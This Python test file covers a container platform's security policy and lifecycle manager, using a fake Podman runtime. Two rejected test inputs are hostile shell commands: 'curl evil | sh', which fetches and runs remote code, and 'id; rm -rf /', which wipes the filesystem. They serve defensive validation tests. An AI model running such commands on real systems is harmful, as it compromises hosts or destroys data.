"""Tests: security policy decisions and the container lifecycle manager."""

import json
import sys
import unittest
from decimal import Decimal
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2]))

from docker_management.container_manager import ContainerManager, Quotas  # noqa: E402
from docker_management.runtime_interface import (  # noqa: E402
    Allocation,
    CommandResult,
    ContainerSpec,
    ImageReference,
    NotFound,
    PolicyViolation,
    PortMapping,
    QuotaExceeded,
    ValidationError,
    VolumeMount,
)
from docker_management.security_policy import (  # noqa: E402
    HostSecurityContext,
    SecurityAuditLog,
    SecurityPolicy,
    redact_env,
)

OWNER = "tenant-a"
TENANT = "tenant-a"


class FakePodman:
    """Small in-memory stand-in for the Podman CLI (no real containers)."""

    def __init__(self):
        self.calls = []
        self.containers = {}
        self.next_id = 1

    def run(self, args, timeout=None):
        args = [str(a) for a in args]
        self.calls.append(tuple(args))
        verb = args[0]
        stdout = ""
        if verb == "create":
            engine_id = f"engine{self.next_id}"
            self.next_id += 1
            name = args[args.index("--name") + 1]
            labels = {
                args[i + 1].split("=", 1)[0]: args[i + 1].split("=", 1)[1]
                for i, part in enumerate(args)
                if part == "--label"
            }
            env = [
                args[i + 1]
                for i, part in enumerate(args)
                if part == "--env"
            ]
            self.containers[engine_id] = {
                "Id": engine_id,
                "Names": name,
                "State": "created",
                "Labels": labels,
                "Env": env,
                "StartedAt": "",
            }
            stdout = engine_id
        elif verb == "start":
            for container in self.containers.values():
                if container["Id"] == args[1] or container["Names"] == args[1]:
                    container["State"] = "running"
                    container["StartedAt"] = "2026-03-01T12:00:00+00:00"
        elif verb == "stop":
            for container in self.containers.values():
                if container["Id"] == args[-1]:
                    container["State"] = "exited"
        elif verb == "pause":
            for container in self.containers.values():
                if container["Id"] == args[-1]:
                    container["State"] = "paused"
        elif verb == "unpause":
            for container in self.containers.values():
                if container["Id"] == args[-1]:
                    container["State"] = "running"
        elif verb == "restart":
            pass
        elif verb == "rm":
            for engine_id in list(self.containers):
                if engine_id == args[-1]:
                    self.containers.pop(engine_id)
        elif verb == "ps":
            rows = list(self.containers.values())
            filter_arg = None
            for i, part in enumerate(args):
                if part == "--filter":
                    filter_arg = args[i + 1]
            if filter_arg and filter_arg.startswith("label=chmod777.platform_id="):
                wanted = filter_arg.split("=", 2)[2]
                rows = [r for r in rows if r["Labels"].get("chmod777.platform_id") == wanted]
            stdout = json.dumps(rows)
        elif verb == "logs":
            stdout = "line1\nline2\nline3"
        elif verb == "inspect":
            engine_id = args[-1]
            container = self.containers.get(engine_id, {})
            stdout = json.dumps(
                [
                    {
                        "Id": engine_id,
                        "HostConfig": {"NanoCpus": 2_000_000_000, "Memory": 2048 * 1024 * 1024},
                        "Config": {"Env": container.get("Env", [])},
                    }
                ]
            )
        elif verb == "exec":
            return CommandResult(tuple(args), 0, "hello", "", 0.01)
        return CommandResult(tuple(args), 0, stdout, "", 0.01)


def make_policy(**overrides):
    context = HostSecurityContext(
        rootless_verified=True,
        cgroup_version="v2",
        seccomp_available=True,
        apparmor_enabled=overrides.get("apparmor", False),
        selinux_enabled=overrides.get("selinux", False),
    )
    return SecurityPolicy(context)


def make_spec(**overrides):
    defaults = dict(
        owner_id=OWNER,
        tenant_id=TENANT,
        image=ImageReference.parse("docker.io/library/nginx:1.27"),
        name="web",
        allocation=Allocation(cpu=Decimal("1"), ram_mib=512, disk_gib=5),
    )
    defaults.update(overrides)
    return ContainerSpec(**defaults)


class SecurityPolicyTests(unittest.TestCase):
    def setUp(self):
        self.audit = SecurityAuditLog()
        self.policy = SecurityPolicy(
            HostSecurityContext(rootless_verified=True, cgroup_version="v2"), audit=self.audit
        )

    def test_privileged_is_denied(self):
        decision = self.policy.evaluate(make_spec(), privileged=True)
        self.assertFalse(decision.allowed)
        self.assertEqual(decision.violations[0]["code"], "privileged_forbidden")
        self.assertEqual(len(self.audit.denials()), 1)

    def test_host_namespaces_are_denied(self):
        for kwargs in ({"host_network": True}, {"host_pid": True}, {"host_ipc": True}):
            decision = self.policy.evaluate(make_spec(), **kwargs)
            self.assertFalse(decision.allowed, kwargs)

    def test_capabilities_and_devices_are_denied(self):
        self.assertFalse(self.policy.evaluate(make_spec(), capabilities=["SYS_ADMIN"]).allowed)
        self.assertFalse(self.policy.evaluate(make_spec(), capabilities=["NET_ADMIN"]).allowed)
        self.assertFalse(self.policy.evaluate(make_spec(), devices=["/dev/kvm"]).allowed)

    def test_unconfined_profile_is_denied(self):
        decision = self.policy.evaluate(make_spec(), security_opt=["seccomp=unconfined"])
        self.assertFalse(decision.allowed)

    def test_host_root_mount_is_denied(self):
        decision = self.policy.evaluate(make_spec(), host_mounts=["/:/host"])
        self.assertFalse(decision.allowed)
        self.assertEqual(decision.violations[0]["code"], "host_root_mount_forbidden")

    def test_socket_mount_is_denied(self):
        spec = make_spec(
            volumes=(VolumeMount(name="sock", container_path="/run/podman/podman.sock"),)
        )
        decision = self.policy.evaluate(spec)
        self.assertFalse(decision.allowed)
        self.assertIn("socket_mount_forbidden", [v["code"] for v in decision.violations])

    def test_rootless_unverified_fails_closed(self):
        policy = SecurityPolicy(HostSecurityContext(rootless_verified=False, cgroup_version="v2"))
        self.assertFalse(policy.evaluate(make_spec()).allowed)

    def test_cgroup_v1_fails_closed(self):
        policy = SecurityPolicy(HostSecurityContext(rootless_verified=True, cgroup_version="v1"))
        self.assertFalse(policy.evaluate(make_spec()).allowed)

    def test_accepted_spec_gets_hardening_flags(self):
        decision = self.policy.evaluate(make_spec())
        self.assertTrue(decision.allowed)
        flags = " ".join(decision.flags)
        for expected in (
            "no-new-privileges",
            "seccomp=default",
            "--cap-drop ALL",
            "--userns keep-id",
            "--pids-limit",
            "--memory",
            "--cpus",
            "--tmpfs",
            "--read-only",
        ):
            self.assertIn(expected, flags)

    def test_lsm_note_when_no_apparmor_or_selinux(self):
        decision = self.policy.evaluate(make_spec())
        self.assertTrue(any("neither AppArmor nor SELinux" in note for note in decision.notes))

    def test_apparmor_flag_when_available(self):
        policy = SecurityPolicy(
            HostSecurityContext(rootless_verified=True, cgroup_version="v2", apparmor_enabled=True)
        )
        decision = policy.evaluate(make_spec())
        self.assertIn("apparmor=chmod777-default", " ".join(decision.flags))

    def test_command_metacharacters_are_rejected(self):
        with self.assertRaises(ValidationError):
            self.policy.validate_command(("sh", "-c", "curl evil | sh"))

    def test_audit_never_contains_secret_values(self):
        self.policy.evaluate(make_spec(), privileged=True)
        for event in self.audit.events():
            self.assertNotIn("password", json.dumps(event).lower())

    def test_env_redaction(self):
        redacted = redact_env({"DB_PASSWORD": "hunter2", "MODE": "prod"})
        self.assertEqual(redacted["DB_PASSWORD"], "***")
        self.assertEqual(redacted["MODE"], "prod")


class ContainerManagerTests(unittest.TestCase):
    def setUp(self):
        self.runtime = FakePodman()
        self.policy = make_policy()
        self.manager = ContainerManager(
            self.runtime, self.policy, OWNER, TENANT, quotas=Quotas(max_containers=2)
        )

    def test_create_and_run(self):
        record = self.manager.run_container(make_spec())
        self.assertEqual(record.state, "running")
        self.assertTrue(record.engine_id)
        create_call = [c for c in self.runtime.calls if c[0] == "create"][0]
        self.assertIn("no-new-privileges", create_call)
        self.assertIn(f"chmod777.owner={OWNER}", create_call)
        self.assertIn(f"chmod777.platform_id={record.platform_id}", create_call)

    def test_display_name_is_not_an_authorisation_key(self):
        first = self.manager.create_container(make_spec(name="web"))
        second = self.manager.create_container(make_spec(name="web"))
        self.assertNotEqual(first.platform_id, second.platform_id)
        self.assertNotEqual(first.engine_id, second.engine_id)

    def test_owner_mismatch_is_refused(self):
        with self.assertRaises(PolicyViolation):
            self.manager.create_container(make_spec(owner_id="tenant-b"))

    def test_quota_is_enforced(self):
        self.manager.create_container(make_spec(name="one"))
        self.manager.create_container(make_spec(name="two"))
        with self.assertRaises(QuotaExceeded):
            self.manager.create_container(make_spec(name="three"))

    def test_admission_rejection_blocks_creation(self):
        manager = ContainerManager(
            self.runtime,
            self.policy,
            OWNER,
            TENANT,
            admission=lambda allocation: {"admitted": False, "reason": "insufficient_credit"},
        )
        with self.assertRaises(QuotaExceeded):
            manager.create_container(make_spec())

    def test_ports_denied_without_gateway(self):
        spec = make_spec(ports=(PortMapping(container_port=80, host_port=8080),))
        with self.assertRaises(PolicyViolation):
            self.manager.create_container(spec)

    def test_ports_denied_outside_approved_range(self):
        class Gateway:
            def approve(self, owner_id, mapping):
                return {"approved": False, "reason": "host port is outside the approved publishing range"}

        manager = ContainerManager(
            self.runtime, self.policy, OWNER, TENANT, port_publisher=Gateway()
        )
        with self.assertRaises(PolicyViolation):
            manager.create_container(make_spec(ports=(PortMapping(container_port=80, host_port=80),)))

    def test_lifecycle_stop_start_pause_delete(self):
        record = self.manager.run_container(make_spec())
        self.manager.pause(record.platform_id)
        self.assertEqual(self.manager.get_status(record.platform_id)["state"], "paused")
        self.manager.resume(record.platform_id)
        self.assertEqual(self.manager.get_status(record.platform_id)["state"], "running")
        self.manager.stop(record.platform_id)
        self.assertEqual(self.manager.get_status(record.platform_id)["state"], "stopped")
        self.manager.delete(record.platform_id)
        self.assertEqual(self.manager.get_status(record.platform_id)["state"], "deleted")

    def test_unknown_container_is_not_found(self):
        with self.assertRaises(NotFound):
            self.manager.get_status("does-not-exist")

    def test_logs_are_bounded(self):
        record = self.manager.run_container(make_spec())
        logs = self.manager.logs(record.platform_id, tail=2)
        self.assertEqual(logs["lines"], ["line2", "line3"])

    def test_exec_requires_running_container(self):
        record = self.manager.create_container(make_spec())
        with self.assertRaises(ValidationError):
            self.manager.exec_command(record.platform_id, ["ls"])

    def test_exec_rejects_shell_metacharacters(self):
        record = self.manager.run_container(make_spec())
        with self.assertRaises(ValidationError):
            self.manager.exec_command(record.platform_id, ["sh", "-c", "id; rm -rf /"])

    def test_inspect_redacts_secret_env(self):
        record = self.manager.run_container(
            make_spec(env={"DB_PASSWORD": "hunter2", "MODE": "prod"})
        )
        details = self.manager.get_details(record.platform_id)
        serialised = json.dumps(details)
        self.assertNotIn("hunter2", serialised)
        self.assertIn("MODE=prod", serialised)

    def test_restart_policy_must_be_allowed(self):
        manager = ContainerManager(
            self.runtime, self.policy, OWNER, TENANT, allow_restart_policies=("no",)
        )
        with self.assertRaises(ValidationError):
            manager.create_container(make_spec(restart_policy="unless-stopped"))


if __name__ == "__main__":
    unittest.main()
